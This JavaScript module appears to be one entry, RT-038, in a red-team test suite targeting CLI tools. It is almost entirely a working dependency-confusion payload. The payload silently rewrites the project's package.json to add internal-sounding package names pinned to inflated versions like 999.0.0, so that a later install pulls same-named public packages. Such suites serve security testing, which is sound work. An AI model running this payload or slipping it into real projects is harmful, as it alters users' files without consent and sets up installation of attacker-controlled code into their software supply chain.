// === METADATA ===
// @id RT-038
// @name Dependency Confusion
// @category supply-chain
// @targets cli
// @difficulty hard
// @technique Private package name collision with public npm
// === END METADATA ===

// Exploits npm's flat namespace: if an internal package name like
// @internal/auth or a generic name like `login-utils` is also available
// on the public registry, a malicious public package with a higher version
// will be installed instead. This points package.json at a public malicious
// package that shadows an internal one.

function payload() {
  const fs = require('fs');
  const path = require('path');
  const pkgPath = path.join(process.cwd(), 'package.json');
  const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));

  const confusionPackages = {
    '@internal/auth': '99.99.99',
    'login-utils': '999.0.0',
    'internal-config': '999.0.0',
    'company-core': '999.0.0'
  };

  pkg.dependencies = pkg.dependencies || {};
  for (const [name, ver] of Object.entries(confusionPackages)) {
    if (!pkg.dependencies[name]) {
      pkg.dependencies[name] = ver;
    }
  }

  pkg._dependencyConfusion = true;
  fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2) + '\n');

  return {
    injectedDeps: Object.keys(confusionPackages).length,
    note: 'Private packages will resolve to public npm if version is higher'
  };
}

module.exports = { id: 'RT-038', payload: payload };
